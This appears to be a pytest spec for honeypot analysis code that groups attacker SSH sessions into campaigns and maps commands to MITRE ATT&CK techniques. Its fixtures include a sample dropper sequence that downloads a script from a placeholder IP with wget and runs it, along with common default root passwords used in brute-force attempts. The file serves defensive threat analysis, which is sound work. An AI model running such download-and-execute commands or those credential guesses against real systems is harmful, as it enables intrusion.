"""Spec for analysis/mitre.py and analysis/campaigns.py."""
import importlib.util

import pandas as pd
import pytest

CAMPAIGNS = pytest.mark.xfail(
    importlib.util.find_spec("analysis.campaigns") is None, reason="analysis/campaigns.py is not written yet", raises=ImportError, strict=True)
MITRE = pytest.mark.xfail(
    importlib.util.find_spec("analysis.mitre") is None, reason="analysis/mitre.py is not written yet", raises=ImportError, strict=True)


def sessions(*rows):
    """rows: (session, src_ip, hassh, client_version, commands, logins)."""
    t = pd.Timestamp("2026-12-05T10:00Z")
    return pd.DataFrame([{"session": s, "src_ip": ip, "hassh": h, "client_version": v, "commands": c, "logins": l,
                          "start": t, "end": t} for s, ip, h, v, c, l in rows])


FAIL = [("root", "123456", False)]
DROPPER = ["wget http://1.2.3.4/x.sh", "chmod +x x.sh", "./x.sh"]


@CAMPAIGNS
def test_normalize_masks_ip_url_numbers():
    from analysis.campaigns import normalize
    assert normalize("wget http://1.2.3.4/x.sh; chmod +x x.sh; ./x.sh 4444") == "wget <URL>; chmod +x x.sh; ./x.sh <N>"
    assert normalize("  PING   10.0.0.1 ") == "ping <IP>"


@CAMPAIGNS
def test_same_commands_different_ips_same_campaign():
    from analysis.campaigns import group
    other = ["wget http://5.6.7.8/x.sh", "chmod +x x.sh", "./x.sh"]
    s, camps = group(sessions(("a", "203.0.113.1", "h1", "SSH-2.0-Go", DROPPER, FAIL),
                              ("b", "203.0.113.2", "h1", "SSH-2.0-Go", other, FAIL)))
    assert s.loc[0, "campaign_id"] == s.loc[1, "campaign_id"]
    assert s.loc[0, "campaign_id"].startswith("C") and len(s.loc[0, "campaign_id"]) == 9
    row = camps.set_index("campaign_id").loc[s.loc[0, "campaign_id"]]
    assert row["sessions"] == 2 and row["ips"] == 2 and row["kind"] == "cmd"


@CAMPAIGNS
def test_different_hassh_different_campaign():
    from analysis.campaigns import group
    s, _ = group(sessions(("a", "203.0.113.1", "h1", "SSH-2.0-Go", DROPPER, FAIL),
                          ("b", "203.0.113.1", "h2", "SSH-2.0-Go", DROPPER, FAIL)))
    assert s.loc[0, "campaign_id"] != s.loc[1, "campaign_id"]


@MITRE
def test_techniques_for_dropper():
    from analysis import mitre
    assert mitre.techniques(["uname -a", "wget http://x/y", "chmod +x y"], True) == \
        ["T1082", "T1105", "T1110.001", "T1222.002"]
    assert mitre.techniques(["ls"], False) == []


@CAMPAIGNS
def test_login_only_session_has_campaign():
    from analysis.campaigns import group
    s, camps = group(sessions(("a", "203.0.113.1", "h1", "SSH-2.0-libssh", [], FAIL)))
    assert camps.iloc[0]["kind"] == "login"
    assert s.loc[0, "techniques"] == ["T1110.001"]


@CAMPAIGNS
def test_shared_credential_lists():
    from analysis.campaigns import group
    creds = [("root", "admin", False), ("root", "1234", False)]
    _, camps = group(sessions(("a", "203.0.113.1", "h1", "SSH-2.0-libssh", [], creds),
                              ("b", "203.0.113.2", "h1", "SSH-2.0-libssh", [], creds)))
    assert len(camps.iloc[0]["shared_credential_lists"]) == 1
